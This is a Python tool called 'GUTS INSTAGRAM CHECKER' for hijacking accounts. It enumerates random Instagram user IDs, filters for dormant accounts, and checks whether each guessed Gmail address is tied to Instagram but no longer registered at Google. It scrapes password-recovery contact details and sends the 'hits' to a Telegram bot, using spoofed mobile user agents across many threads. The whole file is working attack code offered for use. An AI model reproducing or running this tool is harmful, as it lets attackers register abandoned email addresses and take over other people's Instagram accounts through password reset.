import os
import sys
import re
import time
import random
import string
import json
import uuid
import base64
import hashlib
import threading
import requests
from rich.align import Align
from bs4 import BeautifulSoup
from rich.console import Console
from rich.table import Table
from rich.panel import Panel
from rich import box
from rich.live import Live
from rich.text import Text
from user_agent import generate_user_agent
from hashlib import md5
from threading import Thread
from concurrent.futures import ThreadPoolExecutor
import httpx
import subprocess
import base64
import uuid
import random
import time
import json
import string
import hashlib

try:
    import h2
except ImportError:
    subprocess.check_call([sys.executable, "-m", "pip", "install", "h2"])
    import h2

try:
    import httpx
except:
    subprocess.check_call([sys.executable, "-m", "pip", "install", "httpx", "httpx[http2]"])
    import httpx  
import httpx, uuid, time, random, string, uuid, user_agent
try:
    from cfonts import render, say
except:
    os.system("pip install cfonts")

session_web = requests.Session()
session = requests.Session()

import threading


in_memory_tl_data = None

tl_lock = threading.Lock()

class ConfigManager:

    
    O = '\x1b[38;5;208m'
    R = '\033[1;31m'
    X = '\033[1;33m'
    F = '\033[2;32m'
    C = "\033[1;97m"
    B = '\033[2;36m'
    K = '\033[2;35m'
    C1 = '\033[2;35m'
    Rn = "\033[0m"
    BLUE = '\033[94m'
    RESET = '\033[0m'
    BOLD = '\033[1m'
    YELLOW = '\033[93m'
    RED = '\033[91m'
    GREEN = '\033[92m'
    CYAN = '\033[96m'
    MAGENTA = '\033[95m'
    print("\n")
    TOKEN = input(f"{CYAN}Enter Your Token : {RESET}")
    print("\n")
    CHAT_ID = input(f"{CYAN}Enter Your id : {RESET}")
    
    UID_RANGES = {
        "1": (212000000, 259000000),
        "2": (390438486, 495999999),
        "3": (1479010000, 1679010000),
        "4": (2196449603, 2296449607),
        "5": (3313668786, 3913668786),
        "6": (5398785217, 5999785217),
        "7": (8100000000, 8797939245),
        "8": (11254029834, 21254029834),
    }
    
    def __init__(self):
        self.console = Console()
        self.selected_year = None
        self.filter_type = None
        self.uid_min = None
        self.uid_max = None
        self._show_banner()
        self._select_year()
        self._select_filter()
        self._setup_uid_range()
    
    def _show_banner(self):
        self.console.clear()
        
        banner = f"""
[bold cyan]╔══════════════════════════════════════════════════╗[/bold cyan]
[bold cyan]║[/bold cyan]                                                  [bold cyan]║[/bold cyan]
[bold cyan]║[/bold cyan]           [bold white]GUTS INSTAGRAM CHECKER[/bold white]                 [bold cyan]║[/bold cyan]
[bold cyan]║[/bold cyan]           [bold cyan]@{'sul75ta':^5} Channel:@{'sul75tan':^5} [/bold cyan]               [bold cyan]║[/bold cyan]
[bold cyan]║[/bold cyan]                                                  [bold cyan]║[/bold cyan]
[bold cyan]╚══════════════════════════════════════════════════╝[/bold cyan]
"""
        self.console.print(banner)
    
    def _select_year(self):
        self.console.print()
        self.console.print("[bold white]Select Account Creation Year[/bold white]")
        self.console.print("[dim]" + "─" * 40 + "[/dim]")
        self.console.print()
        self.console.print("  [cyan][1][/cyan] [white]2012[/white]     [cyan][5][/cyan] [white]2016[/white]")
        self.console.print("  [cyan][2][/cyan] [white]2013[/white]     [cyan][6][/cyan] [white]2017[/white]")
        self.console.print("  [cyan][3][/cyan] [white]2014[/white]     [cyan][7][/cyan] [white]2018[/white]")
        self.console.print("  [cyan][4][/cyan] [white]2015[/white]     [cyan][8][/cyan] [white]2019[/white]")
        self.console.print()
        self.console.print("[dim]" + "─" * 40 + "[/dim]")
        
        ch = self.console.input("[bold cyan]> [/bold cyan]")
        while ch not in ["1", "2", "3", "4", "5", "6", "7", "8"]:
            self.console.print("[red]Invalid choice[/red]")
            ch = self.console.input("[bold cyan]> [/bold cyan]")
        
        self.selected_year = ch
        self.console.clear()
    
    def _select_filter(self):
        self.console.clear()
        self.console.print()
        self.console.print("[bold white]Select Filter Type[/bold white]")
        self.console.print("[dim]" + "─" * 40 + "[/dim]")
        self.console.print()
        self.console.print("  [cyan][1][/cyan] [white]No Posts[/white]")
        self.console.print("  [cyan][2][/cyan] [white]Only Posts[/white]")
        self.console.print()
        self.console.print("[dim]" + "─" * 40 + "[/dim]")
        
        ch2 = self.console.input("[bold cyan]> [/bold cyan]")
        while ch2 not in ["1", "2"]:
            self.console.print("[red]Invalid choice[/red]")
            ch2 = self.console.input("[bold cyan]> [/bold cyan]")
        
        self.filter_type = ch2
        self.console.clear()
    
    def _setup_uid_range(self):
        self.uid_min, self.uid_max = self.UID_RANGES[self.selected_year]


class GoogleChecker:

    
    def __init__(self):
        self.yy = 'azertyuiopmlkjhgfdsqwxcvbn'
        self.token_ready = False
        Thread(target=self._refresh_token, daemon=True).start()
    def _generate_ua(self):

        return generate_user_agent()
    
    def _refresh_token(self):
        try:
            n1 = ''.join(random.choice(self.yy) for _ in range(random.randrange(6, 9)))
            n2 = ''.join(random.choice(self.yy) for _ in range(random.randrange(3, 9)))
            host = ''.join(random.choice(self.yy) for _ in range(random.randrange(15, 30)))
            
            he3 = {
                "accept": "*/*",
                "accept-language": "ar-IQ,ar;q=0.9,en-IQ;q=0.8,en;q=0.7,en-US;q=0.6",
                "content-type": "application/x-www-form-urlencoded;charset=UTF-8",
                "google-accounts-xsrf": "1",
                "sec-ch-ua": '"Not)A;Brand";v="24", "Chromium";v="116"',
                "sec-ch-ua-mobile": "?1",
                "sec-ch-ua-platform": '"Android"',
                "user-agent": str(self._generate_ua()),
            }
            
            res1 = requests.get(
                'https://accounts.google.com/signin/v2/usernamerecovery?flowName=GlifWebSignIn&flowEntry=ServiceLogin&hl=en-GB',
                headers=he3
            )
            tok = re.search(r'data-initial-setup-data="%.@.null,null,null,null,null,null,null,null,null,&quot;(.*?)&quot;,null,null,null,&quot;(.*?)&', res1.text).group(2)
            
            cookies = {'__Host-GAPS': host}
            headers = {
                'authority': 'accounts.google.com',
                'accept': '*/*',
                'accept-language': 'en-US,en;q=0.9',
                'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
                'google-accounts-xsrf': '1',
                'origin': 'https://accounts.google.com',
                'referer': 'https://accounts.google.com/signup/v2/createaccount?service=mail&continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&parent_directed=true&theme=mn&ddm=0&flowName=GlifWebSignIn&flowEntry=SignUp',
                'user-agent': self._generate_ua(),
            }
            
            data = {
                'f.req': f'["{tok}","{n1}","{n2}","{n1}","{n2}",0,0,null,null,"web-glif-signup",0,null,1,[],1]',
                'deviceinfo': '[null,null,null,null,null,"NL",null,null,null,"GlifWebSignIn",null,[],null,null,null,null,2,null,0,1,"",null,null,2,2]',
            }
            
            response = requests.post(
                'https://accounts.google.com/_/signup/validatepersonaldetails',
                cookies=cookies,
                headers=headers,
                data=data,
            )
            
            tl = str(response.text).split('",null,"')[1].split('"')[0]
            host = response.cookies.get_dict()['__Host-GAPS']
            
            try:
                os.remove('tl.txt')
            except:
                pass
            
            with open('tl.txt', 'a') as f:
                f.write(tl + '//' + host + '\n')
        except Exception as e:
            self._refresh_token()
    
    def check_availability(self, email):
        if '@' in email:
            email = str(email).split('@')[0]
        
        try:
            try:
                with open('tl.txt', 'r') as f:
                    o = f.read().splitlines()[0]
            except:
                self._refresh_token()
                with open('tl.txt', 'r') as f:
                    o = f.read().splitlines()[0]
            
            tl, host = o.split('//')
            cookies = {'__Host-GAPS': host}
            headers = {
                'authority': 'accounts.google.com',
                'accept': '*/*',
                'accept-language': 'en-US,en;q=0.9',
                'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
                'google-accounts-xsrf': '1',
                'origin': 'https://accounts.google.com',
                'referer': f'https://accounts.google.com/signup/v2/createusername?service=mail&continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&parent_directed=true&theme=mn&ddm=0&flowName=GlifWebSignIn&flowEntry=SignUp&TL={tl}',
                'user-agent': self._generate_ua(),
            }
            
            params = {'TL': tl}
            data = f'continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&ddm=0&flowEntry=SignUp&service=mail&theme=mn&f.req=%5B%22TL%3A{tl}%22%2C%22{email}%22%2C0%2C0%2C1%2Cnull%2C0%2C5167%5D&azt=AFoagUUtRlvV928oS9O7F6eeI4dCO2r1ig%3A1712322460888&cookiesDisabled=false&deviceinfo=%5Bnull%2Cnull%2Cnull%2Cnull%2Cnull%2C%22NL%22%2Cnull%2Cnull%2Cnull%2C%22GlifWebSignIn%22%2Cnull%2C%5B%5D%2Cnull%2Cnull%2Cnull%2Cnull%2C2%2Cnull%2C0%2C1%2C%22%22%2Cnull%2Cnull%2C2%2C2%5D&gmscoreversion=undefined&flowName=GlifWebSignIn&'
            
            response = requests.post(
                'https://accounts.google.com/_/signup/usernameavailability',
                params=params,
                cookies=cookies,
                headers=headers,
                data=data,
            )
            
            if '"gf.uar",1' in str(response.text):
                return 'good'
            elif '"er",null,null,null,null,400' in str(response.text):
                self._refresh_token()
                return self.check_availability(email)
            else:
                return 'bad'
        except:
            return self.check_availability(email)


class InstagramChecker:
    
    def __init__(self, google_checker: GoogleChecker, config: ConfigManager):
        self.google = google_checker
        self.config = config
        self.client = httpx.Client(http2=True, timeout=20)
    
    def _generate_android_ua(self):
        devices = [
            {"brand": "samsung", "model": "SM-G973F", "device": "beyond1", "board": "exynos9820", "cpu": "exynos9820"},
            {"brand": "samsung", "model": "SM-A536B", "device": "a53x", "board": "s5e8825", "cpu": "exynos1280"},
            {"brand": "samsung", "model": "SM-S918B", "device": "dm1q", "board": "kalama", "cpu": "qcom"},
            {"brand": "Google", "model": "Pixel 6", "device": "raven", "board": "raven", "cpu": "gs101"},
            {"brand": "Google", "model": "Pixel 7", "device": "panther", "board": "panther", "cpu": "gs201"},
            {"brand": "Xiaomi", "model": "M2102J20SG", "device": "ares", "board": "mt6893", "cpu": "mtk"},
            {"brand": "Xiaomi", "model": "Redmi Note 10", "device": "sweet", "board": "sm6150", "cpu": "qcom"},
            {"brand": "OnePlus", "model": "ONEPLUS A6003", "device": "OnePlus6", "board": "sdm845", "cpu": "qcom"},
            {"brand": "OPPO", "model": "CPH2371", "device": "OP4F1F", "board": "mt6893", "cpu": "mtk"},
            {"brand": "HUAWEI", "model": "ELE-L29", "device": "HWELE", "board": "kirin980", "cpu": "hisilicon"},
        ]
        
        device = random.choice(devices)
        android_version = random.choice(["10", "11", "12", "13", "14"])
        api_level = {"10": "29", "11": "30", "12": "31", "13": "33", "14": "34"}[android_version]
        dpi = random.choice(["320", "360", "394", "411", "420", "440", "450", "480"])
        width = random.choice(["720", "1080", "1440"])
        height = random.choice(["1520", "1600", "2280", "2340", "2400", "2560", "3200"])
        instagram_ver = f"{random.randint(280, 340)}.0.0.{random.randint(10, 40)}.{random.randint(80, 150)}"
        locale = random.choice(["en_US", "en_GB", "ar_SA"])
        random_num = random.randint(300000000, 400000000)
        
        return (f"Instagram {instagram_ver} Android ({api_level}/{android_version}; "
                f"{dpi}dpi; {width}x{height}; {device['brand']}; {device['model']}; "
                f"{device['device']}; {device['board']}; {locale}; {random_num})")
    
    def get_rest_info(self, username):
        android_ua = self._generate_android_ua()
        ig_did = str(uuid.uuid4()).upper()
        mid = base64.b64encode(uuid.uuid4().bytes).decode()[:32]
        
        headers = {
    'accept': '*/*',
    'accept-encoding': 'gzip, deflate, br, zstd',
    'accept-language': 'en-US,en;q=0.9,ar;q=0.8',
    'content-type': 'application/x-www-form-urlencoded',
    'origin': 'https://www.instagram.com',
    'priority': 'u=1, i',
    'referer': 'https://www.instagram.com/accounts/password/reset/?source=fxcal',
    'sec-ch-prefers-color-scheme': 'dark',
    'sec-ch-ua': '"Chromium";v="148", "Google Chrome";v="148", "Not/A)Brand";v="99"',
    'sec-ch-ua-full-version-list': '"Chromium";v="148.0.7778.168", "Google Chrome";v="148.0.7778.168", "Not/A)Brand";v="99.0.0.0"',
    'sec-ch-ua-mobile': '?0',
    'sec-ch-ua-model': '""',
    'sec-ch-ua-platform': '"Windows"',
    'sec-ch-ua-platform-version': '"19.0.0"',
    'sec-fetch-dest': 'empty',
    'sec-fetch-mode': 'cors',
    'sec-fetch-site': 'same-origin',
    'user-agent': 'Mozilla/5.0 (iPad; CPU OS 17_5_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1',
    'x-asbd-id': '359341',
    'x-csrftoken': 'H1CoCux1VkR2aRz7WQsv8lGE95UVqIbM',
    'x-ig-app-id': '936619743392459',
    'x-ig-max-touch-points': '0',
    'x-ig-www-claim': 'hmac.AR3AqgCGaNYKiaGD2p6t-h92EOVCVTLghiUNPQi3RzQ-KVuI',
    'x-instagram-ajax': '1039957696',
    'x-requested-with': 'XMLHttpRequest',
    

}
        r = self.client.post(
                "https://www.instagram.com/api/v1/web/accounts/account_recovery_send_ajax/",
                headers=headers,
                data={"email_or_username": username,
            'flow': 'fxcal',
            'jazoest': '22680',
        }
            ).text
        
        try:
            data = json.loads(r)
            if "message" in data:
                email_match = re.search(r'check\s+([^\s]+?)\s+for a link', data["message"])
                if email_match:
                    return email_match.group(1)
                else:
                    return "No Rest"      
            elif "contact_point" in data:
                   return data["contact_point"]

            else:
                return "No Rest"      
        except:
            return "No Rest"
        
        return "No Rest"
    
    def fetch_profile(self, username, domain):
        url = f'https://www.instagram.com/{username}/'
        
        try:
            response = requests.get(url)
            soup = BeautifulSoup(response.text, 'html.parser')
            meta_description = soup.find('meta', attrs={'name': 'description'})
            name_tag = soup.find('meta', property='og:title')
            
            if meta_description and name_tag:
                content = meta_description.get('content').replace(',', '')
                parts = content.split()
                
                return {
                    'name': name_tag['content'].split('(@')[0].strip(),
                    'username': username,
                    'email': f"{username}@{domain}",
                    'followers': parts[0],
                    'following': parts[2],
                    'posts': parts[4],
                    'url': url,
                    'rest': self.get_rest_info(username)
                }
        except:
            pass
        
        return {
            'username': username,
            'email': f"{username}@{domain}",
            'url': url,
            'rest': self.get_rest_info(username)
        }
    
    def check_email(self, email):
        android_ua = self._generate_android_ua()
        
        url = "https://i.instagram.com/api/v1/users/check_email/"
        headers = {
            'User-Agent': android_ua,
            'content-type': "application/x-www-form-urlencoded; charset=UTF-8"
        }
        
 
        
        try:
            response = self.client.post(url, data=f"email={email}", headers=headers)
            
            if 'email_is_taken' in str(response.text):
                return True
            return False
        except:
            return False



class DisplayManager:

    
    def __init__(self, config: ConfigManager):
        self.config = config
        self.hits = 0
        self.bad_insta = 0
        self.bad_email = 0
        self.current_email = ""
        self.results = []
        self.lock = threading.Lock()
        self._start_display_thread()
    
    def _start_display_thread(self):
        def update_loop():
            while True:
                with self.lock:
                    sys.stdout.write(f"\r       {self.config.F}Hits: {self.hits}{self.config.RESET} | {self.config.R}Bad Insta: {self.bad_insta}{self.config.RESET} | {self.config.X}Bad Email: {self.bad_email}{self.config.RESET} | {self.config.B}By: @sul75tan{self.config.RESET}")
                    sys.stdout.flush()
                time.sleep(0.1)
        
        Thread(target=update_loop, daemon=True).start()
    
    def update_stats(self, hits=None, bad_insta=None, bad_email=None, current_email=None):
        with self.lock:
            if hits is not None:
                self.hits = hits
            if bad_insta is not None:
                self.bad_insta = bad_insta
            if bad_email is not None:
                self.bad_email = bad_email
            if current_email is not None:
                self.current_email = current_email
    
    def print_hit(self, msg):
        with self.lock:
            sys.stdout.write("\n")  
            sys.stdout.write("-" * 50 + "\n")
            sys.stdout.write(msg + "\n")
            sys.stdout.write("-" * 50 + "\n")
            sys.stdout.flush()

class ReportManager:

    
    def __init__(self, config: ConfigManager):
        self.config = config
    
    def send_telegram(self, msg):
        try:
            requests.get(
                f"https://api.telegram.org/bot{self.config.TOKEN}/sendMessage",
                params={"chat_id": self.config.CHAT_ID, "text": msg, "parse_mode": "HTML"},
                timeout=10
            )
        except:
            pass
    
    def save_to_file(self, msg, filename='hits1.txt'):
        with open(filename, 'a', encoding='utf-8') as f:
            f.write(f'{msg}\n')
    
    def format_result(self, data, year, filter_type):
        if 'name' in data:
            msg = f'''
━━━━ soso • Insta & Gmail ━━━━

  Name : {data['name']}
  Username : @{data['username']}
  Email : {data['email']}
  Followers : {data['followers']}
  Following : {data['following']}
  Posts : {data['posts']}
  Year: {year}
  Rest : {data['rest']}
🔗 instagram.com/{data['username']}

━━━━━━ @sul75tan | @sultan555_z ━━━━━━
'''
        else:
            msg = f'''
━━━━ soso • Insta & Gmail ━━━━
  User : @{data['username']}
  Email : {data['email']}
🔗 instagram.com/{data['username']}

━━━━━━━━ @sul75tan ━━━━━━━━
'''
        return msg



class UserCollector:

    
    def __init__(self, config: ConfigManager, insta_checker: InstagramChecker, 
                 display: DisplayManager, reporter: ReportManager):
        self.config = config
        self.insta = insta_checker
        self.display = display
        self.reporter = reporter
        
        self.found_usernames = set()
        self.processed_ids = set()
        self.lock = threading.Lock()
        self.hits = 0
        self.bad_insta = 0
        self.bad_email = 0
    
    def _get_year_display(self):
        year_map = {"1": 2012, "2": 2013, "3": 2014, "4": 2015, 
                    "5": 2016, "6": 2017, "7": 2018, "8": 2019}
        return year_map[self.config.selected_year]
    
    def _should_skip_user(self, user_data):
        username = user_data.get('username', '')
        
        if '_' in username:
            return True
        
        if len(username) < 9:
            return True
        
        is_private = user_data.get('is_private', True)
        follower_count = user_data.get('follower_count', 0)
        following_count = user_data.get('following_count', 0)
        
        if is_private or follower_count > 0 or following_count > 0:
            return True
        
        return False
    
    def _generate_user_agent(self):
        rnd = str(random.randint(150, 999))
        return ("Instagram 311.0.0.32.118 Android ("
                + random.choice(["23/6.0", "24/7.0", "25/7.1.1", "26/8.0", "27/8.1", "28/9.0"])
                + "; " + str(random.randint(100, 1300)) + "dpi; "
                + str(random.randint(200, 2000)) + "x" + str(random.randint(200, 2000)) + "; "
                + random.choice(["SAMSUNG", "HUAWEI", "LGE/lge", "HTC", "ASUS", "ZTE", "ONEPLUS", "XIAOMI", "OPPO", "VIVO", "SONY", "REALME", "INFINIX"])
                + "; SM-T" + rnd + "; SM-T" + rnd + "; qcom; en_US; 545986"
                + str(random.randint(111, 999)) + ")")
    
    def _get_random_id(self):
        while True:
            uid = str(random.randrange(self.config.uid_min, self.config.uid_max))
            with self.lock:
                if uid not in self.processed_ids:
                    self.processed_ids.add(uid)
                    return uid
    
    def _process_user_only_posts(self):
        while True:
            try:
                uid = self._get_random_id()
                lsd = ''.join(random.choices('abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789', k=32))
                
                headers = {
                    'accept': '*/*',
                    'accept-language': 'en,en-US;q=0.9',
                    'content-type': 'application/x-www-form-urlencoded',
                    'origin': 'https://www.instagram.com',
                    'referer': 'https://www.instagram.com/cristiano/following/',
                    'user-agent': self._generate_user_agent(),
                    'x-fb-friendly-name': 'PolarisUserHoverCardContentV2Query',
                    'x-fb-lsd': lsd,
                }
                
                data = {
                    'lsd': lsd,
                    'fb_api_caller_class': 'RelayModern',
                    'fb_api_req_friendly_name': 'PolarisUserHoverCardContentV2Query',
                    'variables': f'{{"userID":"{uid}","username":"cristiano"}}',
                    'server_timestamps': 'true',
                    'doc_id': '7717269488336001',
                }
                

                response = session_web.post('https://www.instagram.com/api/graphql', headers=headers, data=data)
                
                try:
                    resp_json = response.json()
                except:
                    continue
                
                user_data = resp_json.get('data', {}).get('user', {})
                if not user_data:
                    continue
                
                username = user_data.get('username', '')
                follower_count = user_data.get('follower_count', 0)
                following_count = user_data.get('following_count', 0)
                is_private = user_data.get('is_private', True)
                
                with self.lock:
                    if username in self.found_usernames:
                        continue
                
                if not username:
                    continue
                
                if '_' in username or len(username) < 9:
                    continue
                
                if is_private or following_count > 10 or follower_count > 8:
                    continue
                

                lsd2 = ''.join(random.choices('abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789', k=32))
                headers2 = headers.copy()
                headers2['x-fb-lsd'] = lsd2
                
                data2 = {
                    'lsd': lsd2,
                    'fb_api_caller_class': 'RelayModern',
                    'fb_api_req_friendly_name': 'PolarisUserHoverCardContentV2Query',
                    'variables': f'{{"userID":"{uid}","username":"{username}"}}',
                    'server_timestamps': 'true',
                    'doc_id': '7717269488336001',
                }
                

                response2 = session_web.post('https://www.instagram.com/api/graphql', headers=headers2, data=data2)
                
                try:
                    resp_json2 = response2.json()
                except:
                    continue
                

                if not resp_json2.get('data', {}).get('xdt_api__v1__feed__user_timeline_graphql_connection', {}).get('edges'):
                    continue  
                
                with self.lock:
                    self.found_usernames.add(username)
                
                email = f"{username}@gmail.com"
                
                self.display.update_stats(current_email=email)
                
                if self.insta.check_email(email):
                    if self.insta.google.check_availability(email) == 'good':
                        profile_data = self.insta.fetch_profile(username, "gmail.com")
                        

                        with self.lock:
                            self.hits += 1
                            if self.hits % 10 == 0 and os.path.exists("tl.txt"):
                                os.remove("tl.txt")
                        
                        self.display.update_stats(hits=self.hits)
                                                                        
                        year = self._get_year_display()
                        msg = self.reporter.format_result(profile_data, year, self.config.filter_type)
                        self.display.print_hit(msg)
                        self.reporter.send_telegram(msg)
                        self.reporter.save_to_file(msg)
                    else:
                        with self.lock:
                            self.bad_email += 1
                        self.display.update_stats(bad_email=self.bad_email)
                        
                else:
                    with self.lock:
                        self.bad_insta += 1
                    self.display.update_stats(bad_insta=self.bad_insta)
                    
            except Exception:
                continue
                                
    def _process_user(self):
        while True:
            try:
                uid = self._get_random_id()
                lsd = ''.join(random.choices('abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789', k=32))
                
                headers = {
                    'accept': '*/*',
                    'accept-language': 'en,en-US;q=0.9',
                    'content-type': 'application/x-www-form-urlencoded',
                    'origin': 'https://www.instagram.com',
                    'referer': 'https://www.instagram.com/cristiano/following/',
                    'user-agent': self._generate_user_agent(),
                    'x-fb-friendly-name': 'PolarisUserHoverCardContentV2Query',
                    'x-fb-lsd': lsd,
                }
                
                data = {
                    'lsd': lsd,
                    'fb_api_caller_class': 'RelayModern',
                    'fb_api_req_friendly_name': 'PolarisUserHoverCardContentV2Query',
                    'variables': f'{{"userID":"{uid}","username":"cristiano"}}',
                    'server_timestamps': 'true',
                    'doc_id': '7717269488336001',
                }
                

                
                response = session_web.post('https://www.instagram.com/api/graphql', headers=headers, data=data)
                
                try:
                    resp_json = response.json()
                except:
                    continue
                
                user_data = resp_json.get('data', {}).get('user', {})
                if not user_data:
                    continue
                
                username = user_data.get('username', '')
                
                with self.lock:
                    if username in self.found_usernames:
                        continue
                
                if self._should_skip_user(user_data):
                    continue
                
                with self.lock:
                    self.found_usernames.add(username)
                
                email = f"{username}@gmail.com"
                
                self.display.update_stats(current_email=email)
                
                if self.insta.check_email(email):
                    if self.insta.google.check_availability(email) == 'good':
                        profile_data = self.insta.fetch_profile(username, "gmail.com")
                        
                        with self.lock:
                            self.hits += 1
                            if self.hits % 10 == 0 and os.path.exists("tl.txt"):
                                os.remove("tl.txt")
                        
                        self.display.update_stats(hits=self.hits)
                                                                        
                        year = self._get_year_display()
                        msg = self.reporter.format_result(profile_data, year, self.config.filter_type)
                        self.display.print_hit(msg)
                        self.reporter.send_telegram(msg)
                        self.reporter.save_to_file(msg)
                    else:
                        with self.lock:
                            self.bad_email += 1
                        self.display.update_stats(bad_email=self.bad_email)
                        
                else:
                    with self.lock:
                        self.bad_insta += 1
                    self.display.update_stats(bad_insta=self.bad_insta)
                    
                
            except Exception:
                continue
    
    def start(self, thread_count=100):
        threads = []
        target_func = self._process_user  
        if self.config.filter_type == "2":
            target_func = self._process_user_only_posts
            
        for _ in range(thread_count):
            t = Thread(target=target_func)
            t.daemon = True
            t.start()
            threads.append(t)
        
        return threads



def main():
    config = ConfigManager()
    google_checker = GoogleChecker()
    insta_checker = InstagramChecker(google_checker, config)
    display = DisplayManager(config)
    reporter = ReportManager(config)
    collector = UserCollector(config, insta_checker, display, reporter)
    
    threads = collector.start(thread_count=65)
    
    try:
        while True:
            continue
    except KeyboardInterrupt:
        config.console.print("\n[red]تم إيقاف الأداة[/red]")


if __name__ == "__main__":
    main()
